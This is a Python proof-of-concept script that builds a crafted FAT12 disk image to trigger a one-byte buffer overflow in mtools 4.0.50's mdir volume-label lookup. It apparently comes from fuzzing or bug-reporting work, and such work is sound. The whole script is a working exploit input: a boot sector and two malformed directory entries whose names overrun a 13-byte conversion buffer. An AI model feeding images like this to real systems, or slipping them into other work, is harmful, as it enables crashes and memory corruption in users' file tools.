#!/usr/bin/env python3
"""Build a FAT12 image that makes mtools 4.0.50 mdir overflow its shortname buffer.

mdir's volume-label lookup passes a 13-byte buffer into vfat_lookup, which converts an
11-character name with wchar_to_native(). When those 11 characters need more than 12
bytes of UTF-8, safe_iconv fills the buffer and the terminating write lands one byte
past the end. Two crafted root entries are enough; the boot sector below is the one the
fuzzer produced (the image is truncated on purpose, 36 sectors).
"""
import struct, sys

BS = 512
img = bytearray(18432)   # 36 sectors

bs = bytearray(BS)
bs[0:3] = b'\xEB\x3C\x90'
bs[3:11] = b'MTOO4050'   # exactly 8 bytes: a 9-byte literal would shift the BPB
struct.pack_into('<H', bs, 11, 512)   # bytes per sector
bs[13] = 1                            # sectors per cluster
struct.pack_into('<H', bs, 14, 1)     # reserved sectors
bs[16] = 2                            # number of FATs
struct.pack_into('<H', bs, 17, 224)   # root entries
struct.pack_into('<H', bs, 19, 2880)  # total sectors (16-bit), image is truncated
bs[21] = 0xF0                         # media descriptor
struct.pack_into('<H', bs, 22, 9)     # sectors per FAT
struct.pack_into('<H', bs, 24, 18)    # sectors per track
struct.pack_into('<H', bs, 26, 2)     # heads
img[0:BS] = bs

ROOT = (1 + 2 * 9) * BS               # 9728

def entry(name11, attr):
    e = bytearray(32)
    e[0:11] = name11
    e[11] = attr
    return e

img[ROOT:ROOT + 32] = entry(bytes([0xAC, 0xAA, 0xBD, 0xBB, 0xB6, 0xAD, 0xDF, 0xDF, 0xDF, 0xDF, 0xDF]), 0xEF)
img[ROOT + 32:ROOT + 64] = entry(bytes([0xBD, 0xAB, 0xFF, 0xA7, 0xFF, 0xAB, 0xFF, 0xFF, 0xFF, 0x00, 0x00]), 0xF0)

out = sys.argv[1] if len(sys.argv) > 1 else 'poc-wchar.img'
open(out, 'wb').write(img)
print("wrote", out, len(img), "bytes")
